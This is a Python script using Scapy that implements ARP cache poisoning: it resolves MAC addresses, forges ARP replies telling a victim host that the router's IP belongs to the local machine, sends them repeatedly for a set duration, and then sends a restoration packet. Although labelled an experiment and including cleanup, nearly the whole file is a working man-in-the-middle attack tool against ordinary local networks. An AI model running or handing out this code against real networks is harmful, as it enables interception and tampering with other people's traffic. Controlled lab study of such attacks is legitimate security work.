import time
from scapy.all import conf, get_if_addr, get_if_hwaddr, Ether, ARP, srp, sendp


def resolve_mac(target_ip, interface=None):
    """
    Resolve a host's MAC address using an ARP request.

    Args:
        target_ip: IPv4 address of the target host.
        interface: Network interface to use, or Scapy's default.

    Returns:
        The responding host's MAC address, or None if no reply is received.
    """
    if interface is None:
        interface = conf.iface

    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip)

    answered, _ = srp(
        packet,
        iface=interface,
        timeout=2,
        verbose=False
    )

    if answered:
        return answered[0][1][ARP].hwsrc

    return None

def get_interface_info(interface=None):
    if interface is None:
        interface = conf.iface

    return {
        "interface": str(interface),
        "ip": get_if_addr(interface),
        "mac": get_if_hwaddr(interface),
    }

def build_arp_reply(claimed_ip, target_ip, interface=None, advertised_mac=None):
    """
    Construct an ARP reply associating claimed_ip with
    the specified MAC address, or the local interface's MAC by default.

    Resolves the target's MAC automatically.

    Returns:
        A Scapy Ether/ARP packet without transmitting it.
    """
    if interface is None:
        interface = conf.iface

    target_mac = resolve_mac(target_ip, interface)

    if target_mac is None:
        raise ValueError(f"Could not resolve MAC for {target_ip}")

    attacker_mac = get_if_hwaddr(interface)
    sender_mac = advertised_mac or attacker_mac

    packet = (
        Ether(src=attacker_mac, dst=target_mac)
        / ARP(
            op=2,
            psrc=claimed_ip,
            hwsrc=sender_mac,
            pdst=target_ip,
            hwdst=target_mac,
        )
    )

    return packet

def send_arp_reply(packet, interface):
    """
    Transmit a single constructed ARP reply
    over the specified network interface.
    """
    sendp(packet, iface=interface, count=1, verbose=False)

def build_restoration_reply(router_ip, victim_ip, router_mac, interface=None):
    """
    Build an ARP reply restoring the router's legitimate MAC address
    in the victim's ARP cache.

    Returns the packet without transmitting it.
    """
    if interface is None:
        interface = conf.iface

    victim_mac = resolve_mac(victim_ip, interface)

    if victim_mac is None:
        raise ValueError(f"Could not resolve MAC for {victim_ip}")

    packet = (
        Ether(src=router_mac, dst=victim_mac)
        / ARP(
            op=2,
            psrc=router_ip,
            hwsrc=router_mac,
            pdst=victim_ip,
            hwdst=victim_mac,
        )
    )
    return packet

def run_arp_experiment(
    router_ip, victim_ip, interface=None, duration=2,
    advertised_mac=None, interval=1
):
    """
    Run a short ARP poisoning experiment and attempt restoration
    afterward, including when interrupted.
    """
    if interface is None:
        interface = conf.iface

    if duration <= 0 or interval <= 0:
        raise ValueError("Duration and interval must be positive")

    # Discover the legitimate router MAC before poisoning.
    router_mac = resolve_mac(router_ip, interface)

    if router_mac is None:
        raise ValueError(f"Could not resolve router MAC for {router_ip}")

    # Prepare both packets before changing the network.
    poison_packet = build_arp_reply(
        claimed_ip=router_ip,
        target_ip=victim_ip,
        interface=interface,
        advertised_mac=advertised_mac,
    )
    restore_packet = build_restoration_reply(
        router_ip, victim_ip, router_mac, interface
    )


    try:
        end_time = time.monotonic() + duration

        while time.monotonic() < end_time:
            send_arp_reply(poison_packet, interface)
            print("Poisoning packet sent")

            remaining = end_time - time.monotonic()

            if remaining > 0:
                time.sleep(min(interval, remaining))

    finally:
        send_arp_reply(restore_packet, interface)
        print("Restoration packet sent")

if __name__ == "__main__":
    print(get_interface_info())
    print("Router MAC:", resolve_mac("192.168.100.1"))

    packet = build_arp_reply(claimed_ip="192.168.100.1", target_ip="192.168.100.10",)
    packet.show()
